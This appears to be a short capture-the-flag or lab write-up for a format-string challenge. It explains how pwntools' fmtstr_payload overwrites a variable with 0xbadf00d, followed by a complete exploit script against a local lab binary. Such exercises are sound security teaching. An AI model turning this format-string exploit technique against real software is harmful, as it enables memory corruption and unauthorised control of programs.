## Description
Pretty simple, just need to change the changethis variable to `0xbadf00d` to get the flag. We can do this using the pwntools `fmtstr_payload`. We find that the offset to the format string is 11, and since it doesn't inject our format string into a template string before calling printf, `numbwritten` is 0. then we simply just set the address dictionary to the target and pwntools does the heavy lifting.

```python
fmtstr_payload(11, {change: 0xbadf00d}, 0)
```  
## Exploit

```python
#!/usr/bin/env python3

from pwn import *
import sys


context.arch = "x86"
context.bits = 32
change = 0x804c040
TARGET = "/home/lab05/fmtstr-write/target"

payload = fmtstr_payload(11, {change: 0xbadf00d}, 0)
args = [TARGET, payload]

gdbscript = '''
init-pwndbg
b *main
c
'''

if '-d' in sys.argv: 
    p = gdb.debug(args, env={}, gdbscript=gdbscript)
else: 
    p = process(args, env={}) 

p.interactive()

```
